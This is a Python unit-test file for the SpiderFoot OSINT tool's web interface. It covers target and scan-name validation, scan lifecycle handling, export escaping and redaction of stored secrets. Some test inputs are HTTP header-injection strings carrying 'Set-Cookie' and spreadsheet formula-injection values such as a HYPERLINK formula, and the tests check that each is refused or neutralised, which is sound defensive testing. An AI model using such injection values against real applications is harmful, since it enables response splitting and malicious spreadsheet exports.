            'MTQBNhAP58vpWKsns4ZFUDoh5NK7XECVrs': ("MTQBNhAP58vpWKsns4ZFUDoh5NK7XECVrs", "LITECOIN_ADDRESS"),
            'LTC1QR0467SWS40GY7AKTA0K6TARKS2F5TTDLJZP4RZ': ("LTC1QR0467SWS40GY7AKTA0K6TARKS2F5TTDLJZP4RZ", "LITECOIN_ADDRESS"),
            '888tNkZrPN6JsEgekjMnABU4TBzc2Dt29EPAvkRxbANsAnjyPbb3iQ1YBRk1UXcdRsiKc9dhwMVgN5S9cQUiyoogDavup3H': (
                "888tNkZrPN6JsEgekjMnABU4TBzc2Dt29EPAvkRxbANsAnjyPbb3iQ1YBRk1UXcdRsiKc9dhwMVgN5S9cQUiyoogDavup3H", "MONERO_ADDRESS"),
            'DJwRnafcjDbzqWM5vsCphuyQuTc2QB3a8F': ("DJwRnafcjDbzqWM5vsCphuyQuTc2QB3a8F", "DOGECOIN_ADDRESS"),
            'bitcoincash:qpm2qsznhks23z7629mms6s4cwef74vcwvy22gdx6a': (
                "bitcoincash:qpm2qsznhks23z7629mms6s4cwef74vcwvy22gdx6a", "BITCOIN_CASH_ADDRESS"),
            'rHb9CJAWyB4rj91VRWn96DkukG4bwdtyTh': ("rHb9CJAWyB4rj91VRWn96DkukG4bwdtyTh", "XRP_ADDRESS"),
            'XpCNb6S473E5SsrRiE41s7RUNiKUjZFnae': ("XpCNb6S473E5SsrRiE41s7RUNiKUjZFnae", "DASH_ADDRESS"),
        }
        for given, expected in cases.items():
            with self.subTest(given=given):
                self.assertEqual(parse_scan_target(given), expected + (None,))

        refused = {
            None: "not specified", "": "not specified", "   ": "not specified",
            "not a target": "Unrecognised", "999.1.1.1": "IPv4 address", "1.2.3.4/33": "IPv4 netblock",
            "cafe": "IPv6 address", "::::/200": "IPv6 netblock", "0": "AS number", "<b>@x.com": "e-mail",
            "a@b": "e-mail", ("a" * 64) + ".example.com": "host name", '"   "': "name is empty",
            "exam\nple.com": "control", '"Conan\u202eO\'Brien"': "invisible", '"Conan\tO\'Brien"': "control",
            '"' + "x" * 300 + '"': "longer than 255",
            # an address with a wrong checksum is no target at all
            "1BoatSLRHtKNngkdXEeobR76b53LETtpyU": "Unrecognised", "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6T": "Unrecognised",
            # a raw TON address must have 64 hex digits; with fewer it is a malformed IPv6 address
            "0:ca6e321c7cce9ecedf0a8ca2492ec859": "IPv6 address",
        }
        for given, why in refused.items():
            with self.subTest(given=given):
                target, target_type, problem = parse_scan_target(given)
                self.assertIsNone(target)
                self.assertIsNone(target_type)
                self.assertIn(why, problem)

    def test_parse_stored_target_quotes_names_and_undoes_old_escaping(self):
        self.assertEqual(parse_stored_target("Conan O'Brien"), ("Conan O'Brien", "HUMAN_NAME", None))
        # scans started before this change hold the target HTML-escaped
        self.assertEqual(parse_stored_target("Conan O&#x27;Brien"), ("Conan O'Brien", "HUMAN_NAME", None))
        self.assertEqual(parse_stored_target("JohnDoe"), ("JohnDoe", "USERNAME", None))
        # all hex, so it looks like an IPv6 address, which it is not
        self.assertEqual(parse_stored_target("cafe"), ("cafe", "USERNAME", None))
        self.assertEqual(parse_stored_target("spiderfoot.net"), ("spiderfoot.net", "INTERNET_NAME", None))
        self.assertEqual(parse_stored_target("TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t", "TRON_ADDRESS"),
                         ("TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t", "TRON_ADDRESS", None))
        self.assertEqual(parse_stored_target("Ef_lZ1T4NCb2mwkme9h2rJfESCE0W34ma9lWp7-_uY3zXDvq"),
                         ("Ef_lZ1T4NCb2mwkme9h2rJfESCE0W34ma9lWp7-_uY3zXDvq", "TON_ADDRESS", None))
        target, target_type, problem = parse_stored_target("not\na target")
        self.assertIsNone(target)
        self.assertIn("control", problem)

    def test_check_scan_name_keeps_the_name_as_typed(self):
        self.assertEqual(check_scan_name("  Conan O'Brien's <scan> & \"more\" "), ("Conan O'Brien's <scan> & \"more\"", None))
        self.assertEqual(check_scan_name("\u0645\u0631\u062d\u0628\u0627 \U0001F575\ufe0f"), ("\u0645\u0631\u062d\u0628\u0627 \U0001F575\ufe0f", None))
        self.assertEqual(check_scan_name("")[1], "scan name was not specified.")
        self.assertEqual(check_scan_name(None)[1], "scan name was not specified.")
        self.assertEqual(check_scan_name("a\r\nSet-Cookie: x")[1], "the scan name contains control characters.")

    def test_startscan_passes_name_and_target_to_the_scanner_as_typed(self):
        sfwebui = self._webui({'sfp_names': {'name': 'Names', 'descr': '', 'group': [], 'opts': {}, 'optdescs': {}}})
        started = self._capture_scans(sfwebui)
        self._json_request()
        name = "Conan O'Brien <b>scan</b>"
        result = json.loads(sfwebui.startscan(name, '"Conan O\'Brien"', 'module_sfp_names', '', ''))
        self.assertEqual(result[0], "SUCCESS")
        scan_name, scan_id, target, target_type, modules = started[0]
        self.assertEqual((scan_name, scan_id, target, target_type), (name, result[1], "Conan O'Brien", "HUMAN_NAME"))
        self.assertEqual(modules, ['sfp__stor_db', 'sfp_names'])

    def test_startscan_refuses_malformed_targets_and_names(self):
        sfwebui = self._webui()
        started = self._capture_scans(sfwebui)
        self._json_request()
        for target, why in [("999.1.1.1", "IPv4 address"), ("exam\nple.com", "control"), ("cafe", "IPv6 address"),
                            ("not a target", "Unrecognised target type.")]:
            with self.subTest(target=target):
                result = json.loads(sfwebui.startscan("x", target, 'module_sfp_dnsresolve', '', ''))
                self.assertEqual(result[0], "ERROR")
                self.assertIn(why, result[1])
        result = json.loads(sfwebui.startscan("two\nlines", "spiderfoot.net", 'module_sfp_dnsresolve', '', ''))
        self.assertEqual(result, ["ERROR", "Incorrect usage: the scan name contains control characters."])
        self.assertEqual(started, [])

    def test_startscan_html_errors_keep_their_wording(self):
        sfwebui = self._webui()
        self.assertIn("Invalid scan target: it is not a valid IPv4 address.", sfwebui.startscan("x", "999.1.1.1", "m", "", ""))
        self.assertIn("Invalid target type. Could not recognize it as a target SpiderFoot supports.",
                      sfwebui.startscan("x", "not a target", "m", "", ""))

    def test_targettype_agrees_with_startscan(self):
        sfwebui = self._webui()
        self.assertEqual(sfwebui.targettype('"Conan O\'Brien"')['type'], "HUMAN_NAME")
        self.assertEqual(sfwebui.targettype("o'brien@example.com")['type'], "EMAILADDR")
        self.assertIsNone(sfwebui.targettype("999.1.1.1")['type'])
        self.assertEqual(sfwebui.targettype(" 999.1.1.1 ")['target'], "999.1.1.1")

    def test_startscan_refuses_a_name_or_target_given_twice(self):
        # CherryPy hands a field sent twice over as a list; it was stored as the name "['a', 'b']"
        sfwebui = self._webui()
        started = self._capture_scans(sfwebui)
        self._json_request()
        self.assertEqual(json.loads(sfwebui.startscan(["a", "b"], "spiderfoot.net", 'module_sfp_dnsresolve', '', '')),
                         ["ERROR", "Incorrect usage: the scan name was given more than once."])
        self.assertEqual(json.loads(sfwebui.startscan("a", ["spiderfoot.net", "example.com"], 'module_sfp_dnsresolve', '', '')),
                         ["ERROR", "The scan target was given more than once."])
        self.assertEqual(started, [])
        self.assertEqual(sfwebui.targettype(["spiderfoot.net", "example.com"]),
                         {'target': '', 'type': None, 'descr': None, 'scantarget': None})

    def test_error_page_404_declares_its_charset(self):
        import cherrypy
        page = self._webui().error_page_404("404 Not Found", None, None, None)
        self.assertIn("Not found · SpiderFoot", page)
        self.assertEqual(cherrypy.response.headers['Content-Type'], 'text/html;charset=utf-8')

    def test_rerunscan_scans_the_target_as_typed(self):
        import cherrypy
        sfwebui = self._webui()
        started = self._capture_scans(sfwebui)
        for stored, expected in [("Conan O'Brien", ("Conan O'Brien", "HUMAN_NAME")),
                                 ("Conan O&#x27;Brien", ("Conan O'Brien", "HUMAN_NAME")),
                                 ("JohnDoe", ("JohnDoe", "USERNAME"))]:
            with self.subTest(stored=stored):
                scan_id, _ = self._scan("O&#x27;Brien scan", stored)
                with self.assertRaises(cherrypy.HTTPRedirect):
                    sfwebui.rerunscan(scan_id)
                self.assertEqual(started[-1][0], "O'Brien scan")
                self.assertEqual(started[-1][2:4], expected)

    def test_rerunscanmulti_reruns_name_targets(self):
        # it used to refuse every human name and user name: they are stored without quotes
        import cherrypy
        sfwebui = self._webui()
        started = self._capture_scans(sfwebui)
        first, _ = self._scan("person", "Conan O'Brien")
        second, _ = self._scan("domain", "spiderfoot.net")
        with self.assertRaises(cherrypy.HTTPRedirect) as raised:
            sfwebui.rerunscanmulti(f"{first},{second}")
        self.assertEqual(raised.exception.status, 303)
        self.assertEqual([s[2:4] for s in started], [("Conan O'Brien", "HUMAN_NAME"), ("spiderfoot.net", "INTERNET_NAME")])

    def test_scan_pages_and_lists_show_typed_values_escaped_once(self):
        scan_id, _ = self._scan("Conan O'Brien <b>", "Conan O'Brien")
        sfwebui = self._webui()
        page = sfwebui.scaninfo(scan_id)
        self.assertIn("Conan O&#39;Brien &lt;b&gt;", page)
        self.assertNotIn("&amp;#", page)
        self.assertNotIn("<b>", page)
        row = next(r for r in sfwebui.scanlist() if r[0] == scan_id)
        self.assertEqual(row[1:3], ["Conan O'Brien <b>", "Conan O'Brien"])
        self.assertEqual(sfwebui.scanstatus(scan_id)[:2], ["Conan O'Brien <b>", "Conan O'Brien"])
        clone = sfwebui.clonescan(scan_id)
        self.assertIn('&#34;Conan O&#39;Brien&#34;', clone)
        graph = sfwebui.scangraph(scan_id)
        self.assertEqual((graph['scan']['name'], graph['scan']['target']), ("Conan O'Brien <b>", "Conan O'Brien"))

    def test_exports_quote_scan_names_in_file_names(self):
        import cherrypy
        name = 'evil";\r\nSet-Cookie: x=1; \u015e\u00fckr\u00fc O\'Brien'
        self.assertEqual(content_disposition("SpiderFoot.csv"),
                         'attachment; filename="SpiderFoot.csv"; filename*=UTF-8\'\'SpiderFoot.csv')
        header = content_disposition(f"{name}-SpiderFoot.csv")
        self.assertNotIn("\r", header)
        self.assertNotIn("\n", header)
        self.assertEqual(header.count('"'), 2)
        self.assertIn("filename*=UTF-8''evil%22%3B%0D%0ASet-Cookie%3A%20x%3D1%3B%20%C5%9E%C3%BCkr%C3%BC%20O%27Brien-SpiderFoot.csv", header)
        scan_id, _ = self._scan("Conan O'Brien", "Conan O'Brien", [("HUMAN_NAME", "=HYPERLINK(\"http://x.example\",\"y\")")])
        sfwebui = self._webui()
        sfwebui.scaneventresultexportmulti(scan_id, "csv")
        self.assertEqual(cherrypy.response.headers['Content-Disposition'],
                         "attachment; filename=\"Conan O_Brien-SpiderFoot.csv\"; filename*=UTF-8''Conan%20O%27Brien-SpiderFoot.csv")

    def test_excel_exports_keep_formula_like_values_as_text(self):
        import io
        import openpyxl
        value = '=HYPERLINK("http://x.example","y")'
        scan_id, _ = self._scan("=1+1", "example.com", [("INTERNET_NAME", value)])
        book = openpyxl.load_workbook(io.BytesIO(self._webui().scaneventresultexportmulti(scan_id, "xlsx")))
        sheet = book["INTERNET_NAME"]
        self.assertEqual((sheet["A2"].value, sheet["A2"].data_type), ("=1+1", "s"))
        self.assertEqual((sheet["F2"].value, sheet["F2"].data_type), (value, "s"))

    def _status_scan(self, status):
        scan_id, _ = self._scan(status.lower(), "example.com")
        SpiderFootDb(self.default_options).scanInstanceSet(scan_id, status=status)
        return scan_id

    def test_stopscan_asks_scans_to_stop_from_creation_until_they_end(self):
        sfwebui = self._webui()
        for status in ("CREATED", "INITIALIZING", "STARTING", "STARTED", "RUNNING"):
            with self.subTest(status=status):
                scan_id = self._status_scan(status)
                self.assertEqual(sfwebui.stopscan(scan_id), "")
                self.assertEqual(SpiderFootDb(self.default_options).scanInstanceGet(scan_id)[5], "ABORT-REQUESTED")

    def test_stopscan_on_a_stopping_scan_succeeds_and_changes_nothing(self):
        sfwebui = self._webui()
        for status in ("ABORT-REQUESTED", "ABORTING"):
            with self.subTest(status=status):
                scan_id = self._status_scan(status)
                self.assertEqual(sfwebui.stopscan(scan_id), "")
                self.assertEqual(SpiderFootDb(self.default_options).scanInstanceGet(scan_id)[5], status)

    def test_stopscan_says_plainly_why_a_scan_cannot_be_stopped(self):
        sfwebui = self._webui()
        for status, message in [("FINISHED", "has already finished."), ("ABORTED", "has already aborted."),
                                ("ERROR-FAILED", "has failed, so it is not running."),
                                ("PAUSED", "is PAUSED, so it cannot be stopped.")]:
            with self.subTest(status=status):
                scan_id = self._status_scan(status)
                answer = sfwebui.stopscan(scan_id)
                self.assertEqual(answer['error'], {'http_status': '400', 'message': f"Scan {scan_id} {message}"})
                self.assertNotIn("restart SpiderFoot", answer['error']['message'])
                self.assertEqual(SpiderFootDb(self.default_options).scanInstanceGet(scan_id)[5], status)

    def test_stopscan_checks_every_scan_before_stopping_any(self):
        running = self._status_scan("RUNNING")
        finished = self._status_scan("FINISHED")
        answer = self._webui().stopscan(f"{running},{finished}")
        self.assertIn("has already finished", answer['error']['message'])
        self.assertEqual(SpiderFootDb(self.default_options).scanInstanceGet(running)[5], "RUNNING")

    def test_stopscan_never_marks_a_scan_that_ended_meanwhile(self):
        from unittest import mock
        scan_id = self._status_scan("RUNNING")
        real = SpiderFootWebUi.stopRefusal
        calls = []

        def finishes_after_the_check(sid, status):
            calls.append(status)
            answer = real(sid, status)
            if len(calls) == 1:  # the scanner finishes between the check and the update
                SpiderFootDb(self.default_options).scanInstanceSet(sid, status="FINISHED")
            return answer

        with mock.patch.object(SpiderFootWebUi, 'stopRefusal', staticmethod(finishes_after_the_check)):
            answer = self._webui().stopscan(scan_id)
        self.assertEqual(calls, ["RUNNING", "FINISHED"])
        self.assertIn("has already finished", answer['error']['message'])
        self.assertEqual(SpiderFootDb(self.default_options).scanInstanceGet(scan_id)[5], "FINISHED")

    def test_saved_former_default_user_agent_gives_way_to_the_new_default(self):
        """Saving Settings stored every option, so many databases hold the old Firefox 62 default."""
        from spiderfoot import config as spiderfoot_config
        old = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:62.0) Gecko/20100101 Firefox/62.0"
        dbh = SpiderFootDb(self.default_options, init=True)
        self.addCleanup(SpiderFootDb(self.default_options).configClear)
        self.default_options['_useragent'] = spiderfoot_config.DEFAULT_USER_AGENT
        dbh.configSet({'_useragent': old, '_fetchtimeout': '9'})
        sfwebui = self._webui()
        self.assertEqual(sfwebui.config['_useragent'], spiderfoot_config.DEFAULT_USER_AGENT)
        self.assertEqual(sfwebui.config['_fetchtimeout'], 9)
        dbh.configSet({'_useragent': 'MyCrawler/1.0 (+https://example.com/bot)'})
        self.assertEqual(self._webui().config['_useragent'], 'MyCrawler/1.0 (+https://example.com/bot)')

    def test_default_config_is_fresh_and_current(self):
        from spiderfoot.config import DEFAULT_USER_AGENT, default_config, global_option_descriptions, saved_settings
        first, second = default_config(), default_config("/tmp/x.db")
        self.assertIsNot(first, default_config())
        self.assertEqual(second['__database'], "/tmp/x.db")
        self.assertTrue(first['__database'].endswith("/spiderfoot.db"))
        self.assertEqual(first['_useragent'], DEFAULT_USER_AGENT)
        self.assertRegex(DEFAULT_USER_AGENT, r"^Mozilla/5\.0 \(Windows NT 10\.0; Win64; x64; rv:(\d+)\.0\) Gecko/20100101 Firefox/\1\.0$")
        self.assertIn("replace it", global_option_descriptions()['_useragent'])
        self.assertEqual(saved_settings({'_useragent': 'x', 'sfp_a:b': 'c'}), {'_useragent': 'x', 'sfp_a:b': 'c'})

    def test_startscan_use_case_in_any_case(self):
        """sfcli documents lowercase use cases ("passive"); the new-scan page sends "Passive"."""
        modules = {'sfp_passive': {'name': 'P', 'descr': '', 'group': ['Passive', 'Footprint'], 'opts': {}, 'optdescs': {}},
                   'sfp_active': {'name': 'A', 'descr': '', 'group': ['Investigate'], 'opts': {}, 'optdescs': {}},
                   'sfp_nogroup': {'name': 'N', 'descr': '', 'opts': {}, 'optdescs': {}}}
        sfwebui = self._webui(modules)
        started = self._capture_scans(sfwebui)
        self._json_request()
        for usecase in ("passive", "Passive", "PASSIVE"):
            with self.subTest(usecase=usecase):
                self.assertEqual(json.loads(sfwebui.startscan("x", "example.com", "", "", usecase))[0], "SUCCESS")
                self.assertEqual(started[-1][4], ['sfp__stor_db', 'sfp_passive'])
        json.loads(sfwebui.startscan("x", "example.com", "", "", "all"))
        self.assertEqual(started[-1][4], ['sfp__stor_db', 'sfp_active', 'sfp_nogroup', 'sfp_passive'])
        self.assertEqual(json.loads(sfwebui.startscan("x", "example.com", "", "", "nonsense")),
                         ["ERROR", "Incorrect usage: no modules specified for scan."])

    # ------------------------------------------------------------------
    # Scans whose scanner died, deleting, reruns by seed type, optional keys

    def _private_db(self):
        """Give this test a database of its own.

        Every SpiderFootWebUi start-up (in any test, in any pytest-xdist worker)
        sweeps the shared test database for scans whose scanner is proven dead,
        so it could end this test's dead-scanner scans before the test does.
        """
        import os
        import shutil
        import tempfile
        folder = tempfile.mkdtemp(prefix="sfwebui-")
        self.addCleanup(shutil.rmtree, folder, True)
        self.default_options['__database'] = os.path.join(folder, "spiderfoot.db")
        SpiderFootDb(self.default_options, init=True).close()

    def _lock(self, scan_id, alive):
        """A scanner lock for a scan: held by this process, or left by a scanner that is gone."""
        from spiderfoot.db import SpiderFootScannerLock
        lock = SpiderFootScannerLock.claim(self.default_options['__database'], scan_id)
        self.assertIsNotNone(lock)
        if alive:
            self.addCleanup(lock.release)
        else:
            import os
            os.close(lock._fd)
            lock._fd = None
            self.addCleanup(SpiderFootScannerLock.discard, self.default_options['__database'], scan_id)
        return lock

    def _status_of(self, scan_id):
        row = SpiderFootDb(self.default_options).scanInstanceGet(scan_id)
        return row[5] if row else None

    UNKNOWN_HINT = (" SpiderFoot cannot tell whether its scanner is still running (an older SpiderFoot, or another "
                    "machine, started it). If you are sure it is not, delete it with force.")

    def test_scandelete_refuses_every_state_of_a_scan_that_has_not_ended(self):
        # these scans have no scanner lock file, like those of an older SpiderFoot: liveness unknown
        sfwebui = self._webui()
        for status in ("CREATED", "INITIALIZING", "STARTING", "STARTED", "RUNNING", "ABORT-REQUESTED", "ABORTING"):
            with self.subTest(status=status):
                scan_id = self._status_scan(status)
                answer = sfwebui.scandelete(scan_id)
                self.assertEqual(answer['error']['http_status'], '400')
                if status in ("ABORT-REQUESTED", "ABORTING"):
                    self.assertEqual(answer['error']['message'],
                                     f"Scan {scan_id} is stopping. You can delete it once it has stopped." + self.UNKNOWN_HINT)
                else:
                    self.assertEqual(answer['error']['message'],
                                     f"Scan {scan_id} is {status}. You cannot delete a scan that has not ended: stop it first."
                                     + self.UNKNOWN_HINT)
                self.assertEqual(self._status_of(scan_id), status)
        for status in ("FINISHED", "ABORTED", "ERROR-FAILED"):
            with self.subTest(status=status):
                scan_id = self._status_scan(status)
                self.assertEqual(sfwebui.scandelete(scan_id), "")
                self.assertIsNone(self._status_of(scan_id))

    def test_scandelete_checks_every_scan_before_deleting_any(self):
        finished = self._status_scan("FINISHED")
        running = self._status_scan("RUNNING")
        answer = self._webui().scandelete(f"{finished},{running}")
        self.assertIn("has not ended", answer['error']['message'])
        self.assertEqual(self._status_of(finished), "FINISHED")

    def test_scandelete_deletes_a_scan_whose_scanner_is_proven_dead(self):
        self._private_db()
        sfwebui = self._webui()
        for status in ("RUNNING", "ABORT-REQUESTED", "CREATED"):
            with self.subTest(status=status):
                scan_id = self._status_scan(status)
                self._lock(scan_id, alive=False)
                self.assertEqual(sfwebui.scandelete(scan_id), "")
                self.assertIsNone(self._status_of(scan_id))

    def test_scandelete_refuses_a_scan_whose_scanner_is_alive(self):
        self._private_db()
        scan_id = self._status_scan("RUNNING")
        self._lock(scan_id, alive=True)
        answer = self._webui().scandelete(scan_id)
        self.assertIn("has not ended", answer['error']['message'])
        self.assertEqual(self._status_of(scan_id), "RUNNING")

    def test_stopscan_ends_a_scan_whose_scanner_is_proven_dead(self):
        self._private_db()
        sfwebui = self._webui()
        for status in ("CREATED", "RUNNING", "ABORT-REQUESTED", "ABORTING"):
            with self.subTest(status=status):
                scan_id = self._status_scan(status)
                self._lock(scan_id, alive=False)
                self.assertEqual(sfwebui.stopscan(scan_id), "")
                self.assertEqual(self._status_of(scan_id), "ABORTED")
                self.assertGreater(SpiderFootDb(self.default_options).scanInstanceGet(scan_id)[4], 0)

    def test_stopscan_of_a_live_scanner_only_asks_it_to_stop(self):
        self._private_db()
        scan_id = self._status_scan("RUNNING")
        self._lock(scan_id, alive=True)
        self.assertEqual(self._webui().stopscan(scan_id), "")
        self.assertEqual(self._status_of(scan_id), "ABORT-REQUESTED")

    def test_startup_ends_only_the_scans_whose_scanner_is_proven_dead(self):
        self._private_db()
        dead = self._status_scan("RUNNING")
        self._lock(dead, alive=False)
        stopping = self._status_scan("ABORT-REQUESTED")
        self._lock(stopping, alive=False)
        live = self._status_scan("RUNNING")
        self._lock(live, alive=True)
        unknown = self._status_scan("STARTED")  # no lock file: an older scan, or another machine
        self._webui()
        self.assertEqual(self._status_of(dead), "ERROR-FAILED")
        self.assertEqual(self._status_of(stopping), "ABORTED")
        self.assertEqual(self._status_of(live), "RUNNING")
        self.assertEqual(self._status_of(unknown), "STARTED")

    def test_startup_survives_a_failing_sweep(self):
        from unittest import mock
        with mock.patch('sfwebui.sweepOrphanedScans', side_effect=IOError("locked")):
            self.assertIsInstance(self._webui(), SpiderFootWebUi)

    # ------------------------------------------------------------------
    # Forced deletion of scans whose scanner's liveness is unknown

    def _forced_lines(self, logs):
        return [line for line in logs.output if "forced by the operator" in line]

    def test_scandelete_with_force_still_refuses_a_scan_whose_scanner_is_alive(self):
        self._private_db()
        sfwebui = self._webui()
        for status in ("RUNNING", "CREATED", "ABORT-REQUESTED"):
            with self.subTest(status=status):
                scan_id = self._status_scan(status)
                self._lock(scan_id, alive=True)
                for force in ("1", "true"):
                    answer = sfwebui.scandelete(scan_id, force=force)
                    self.assertEqual(answer['error'], {
                        'http_status': '400',
                        'message': f"Scan {scan_id} is {status} and its scanner process is running, so it cannot be "
                                   "deleted, not even with force: stop it first."})
                self.assertEqual(self._status_of(scan_id), status)

    def test_scandelete_with_force_refuses_a_held_lock_whatever_its_file_says(self):
        # a live scanner whose lock file names another host (its host name
        # changed meanwhile, with no boot ID to compare) or cannot be read
        import json as _json
        self._private_db()
        sfwebui = self._webui()
        for content in (_json.dumps({"scan": "x", "pid": 1, "host": "elsewhere.invalid", "boot": "another-kernel"}),
                        "", "not json"):
            with self.subTest(content=content):
                scan_id = self._status_scan("RUNNING")
                lock = self._lock(scan_id, alive=True)
                with open(lock.path, "w", encoding="utf-8") as f:
                    f.write(content)
                self.assertEqual({row[0]: row for row in sfwebui.scanlist()}[scan_id][9], "alive")
                answer = sfwebui.scandelete(scan_id, force="1")
                self.assertIn("its scanner process is running, so it cannot be deleted, not even with force",
                              answer['error']['message'])
                self.assertEqual(self._status_of(scan_id), "RUNNING")

    def test_scandelete_with_force_logs_one_line_per_scan_named_twice(self):
        self._private_db()
        sfwebui = self._webui()
        scan_id = self._status_scan("RUNNING")
        with self.assertLogs('spiderfoot.sfwebui', 'WARNING') as logs:
            self.assertEqual(sfwebui.scandelete(f"{scan_id},{scan_id}", force="1"), "")
        self.assertIsNone(self._status_of(scan_id))
        self.assertEqual(len(self._forced_lines(logs)), 1)

    def test_scandelete_with_force_deletes_a_scan_whose_liveness_is_unknown(self):
        # no lock file: a scan an older SpiderFoot left active, which could never be deleted
        self._private_db()
        sfwebui = self._webui()
        for status in ("RUNNING", "ABORT-REQUESTED", "ABORTING", "CREATED"):
            with self.subTest(status=status):
                scan_id = self._status_scan(status)
                with self.assertLogs('spiderfoot.sfwebui', 'WARNING') as logs:
                    self.assertEqual(sfwebui.scandelete(scan_id, force="1"), "")
                self.assertIsNone(self._status_of(scan_id))
                self.assertEqual(self._forced_lines(logs), [
                    f"WARNING:spiderfoot.sfwebui:Scan [{scan_id}] was {status} and SpiderFoot could not tell whether "
                    "its scanner was still running: deleted, forced by the operator."])

    def test_scandelete_without_force_refuses_a_scan_whose_liveness_is_unknown(self):
        self._private_db()
        sfwebui = self._webui()
        scan_id = self._status_scan("RUNNING")
        for force in (None, "", "0", "false", ["1", "1"]):
            with self.subTest(force=force):
                answer = sfwebui.scandelete(scan_id, force=force)
                self.assertEqual(answer['error']['message'],
                                 f"Scan {scan_id} is RUNNING. You cannot delete a scan that has not ended: stop it first."
                                 + self.UNKNOWN_HINT)
                self.assertEqual(self._status_of(scan_id), "RUNNING")

    def test_scandelete_with_force_checks_every_scan_and_logs_only_forced_ones(self):
        self._private_db()
        sfwebui = self._webui()
        finished = self._status_scan("FINISHED")
        unknown = self._status_scan("ABORT-REQUESTED")
        alive = self._status_scan("RUNNING")
        self._lock(alive, alive=True)
        answer = sfwebui.scandelete(f"{finished},{unknown},{alive}", force="1")
        self.assertIn("not even with force", answer['error']['message'])
        self.assertEqual((self._status_of(finished), self._status_of(unknown)), ("FINISHED", "ABORT-REQUESTED"))
        with self.assertLogs('spiderfoot.sfwebui', 'WARNING') as logs:
            self.assertEqual(sfwebui.scandelete(f"{finished},{unknown}", force="1"), "")
        self.assertEqual((self._status_of(finished), self._status_of(unknown)), (None, None))
        self.assertEqual(len(self._forced_lines(logs)), 1)
        self.assertIn(f"Scan [{unknown}]", self._forced_lines(logs)[0])

    def test_scanlist_says_whether_a_scan_that_has_not_ended_has_a_live_scanner(self):
        self._private_db()
        sfwebui = self._webui()
        alive = self._status_scan("RUNNING")
        self._lock(alive, alive=True)
        unknown = self._status_scan("ABORT-REQUESTED")
        finished = self._status_scan("FINISHED")
        rows = {row[0]: row for row in sfwebui.scanlist()}
        self.assertEqual([len(rows[i]) for i in (alive, unknown, finished)], [10, 10, 10])
        self.assertEqual((rows[alive][9], rows[unknown][9], rows[finished][9]), ("alive", "unknown", None))

    # ------------------------------------------------------------------
    # Scans whose scanner dies while the web UI keeps running

    def test_sweep_throttle_runs_at_most_once_per_interval(self):
        from sfwebui import SweepThrottle
        now = [100.0]
        throttle = SweepThrottle(30, clock=lambda: now[0])
        self.assertTrue(throttle.claim())
        for later in (0, 1, 29.99):
            now[0] = 100.0 + later
            self.assertFalse(throttle.claim())
        now[0] = 130.0
        self.assertTrue(throttle.claim())
        self.assertFalse(throttle.claim())

    def test_scan_reads_end_scans_whose_scanner_died_at_most_every_30_seconds(self):
        from unittest import mock
        import sfwebui as module
        self.assertEqual(module.ORPHAN_SWEEP_INTERVAL, 30)
        self._private_db()
        sfwebui = self._webui()
        now = [5000.0]
        sfwebui._orphanSweep = module.SweepThrottle(module.ORPHAN_SWEEP_INTERVAL, clock=lambda: now[0])
        first = self._status_scan("RUNNING")
        self._lock(first, alive=False)  # its scanner died after the server started
        with mock.patch('sfwebui.sweepOrphanedScans', wraps=module.sweepOrphanedScans) as sweep:
            sfwebui.scanlist()
            self.assertEqual(self._status_of(first), "ERROR-FAILED")
            self.assertEqual(sweep.call_count, 1)

            stopping = self._status_scan("ABORT-REQUESTED")
            self._lock(stopping, alive=False)  # a dead scan with no Stop or Delete button
            now[0] += 29.9
            rows = {row[0]: row for row in sfwebui.scanlist()}
            sfwebui.scanstatus(stopping)
            sfwebui.query("SELECT guid FROM tbl_scan_instance")
            self.assertEqual(sweep.call_count, 1)
            self.assertEqual(self._status_of(stopping), "ABORT-REQUESTED")
            self.assertEqual(rows[stopping][9], "dead")  # meanwhile the list offers a plain Delete

            now[0] += 0.2  # 30.1 seconds after the first sweep: the MCP web backend reads through /query
            self.assertEqual(sfwebui.query("SELECT 1 AS ok"), [{'ok': 1}])
            self.assertEqual(sweep.call_count, 2)
            self.assertEqual(self._status_of(stopping), "ABORTED")

            now[0] += 30
            self.assertEqual(sfwebui.scanstatus(stopping)[5], "ABORTED")
            self.assertEqual(sweep.call_count, 3)

    def test_scan_reads_survive_a_failing_sweep(self):
        from unittest import mock
        sfwebui = self._webui()
        sfwebui._orphanSweep = None  # every read sweeps
        scan_id = self._status_scan("FINISHED")
        with mock.patch('sfwebui.sweepOrphanedScans', side_effect=IOError("database is locked")), \
                self.assertLogs('spiderfoot.sfwebui', 'ERROR') as logs:
            self.assertIn(scan_id, [row[0] for row in sfwebui.scanlist()])
            self.assertEqual(sfwebui.scanstatus(scan_id)[5], "FINISHED")
        self.assertIn("Could not check for scans whose scanner died: database is locked", logs.output[0])

    # ------------------------------------------------------------------
    # Secrets on the settings page

    def test_is_secret_option(self):
        from sfwebui import is_secret_option
        for name in ("api_key", "API_KEY", "apikey", "censys_api_key", "api_key_password", "password", "searxng_password",
                     "passwd", "_socks5pwd", "client_secret", "auth_header_secret", "searxng_auth_header_secret",
                     "api_key_auth_token", "token", "cookie_file", "session_cookie"):
            with self.subTest(name=name):
                self.assertTrue(is_secret_option(name))
        for name in ("username", "searxng_username", "_socks4user", "url", "searxng_url", "max_results", "_useragent", ""):
            with self.subTest(name=name):
                self.assertFalse(is_secret_option(name))

    def _secret_modules(self):
        return {
            'sfp_fake': {
                'name': 'Fake', 'descr': 'A fake module', 'group': [], 'labels': ['apikey'], 'cats': [],
                'opts': {'api_key': 'KEY-<b>-0123456789', 'searxng_password': 'pw-SEARX-998877',
                         'auth_header_secret': 'Authorization: Bearer tok-ABCDEF', 'cookie_file': '/home/me/cookies.txt',
                         'empty_token': '', 'username': 'operator-bob', 'usecookies': True, 'max_results': 20},
                'optdescs': {},
                'meta': {},
            },
        }

    def test_opts_never_writes_a_stored_secret_into_the_page(self):
        import re
        sfwebui = self._webui(self._secret_modules())
        sfwebui.config['_socks5pwd'] = 'socks-pass-4455'
        page = sfwebui.opts()
        for secret in ('KEY-', '0123456789', 'pw-SEARX-998877', 'tok-ABCDEF', 'Bearer', '/home/me/cookies.txt', 'socks-pass-4455'):
            self.assertNotIn(secret, page)

        def field(oid):
            return re.search(rf'<input [^>]*id="{re.escape(oid)}"[^>]*>', page).group(0)

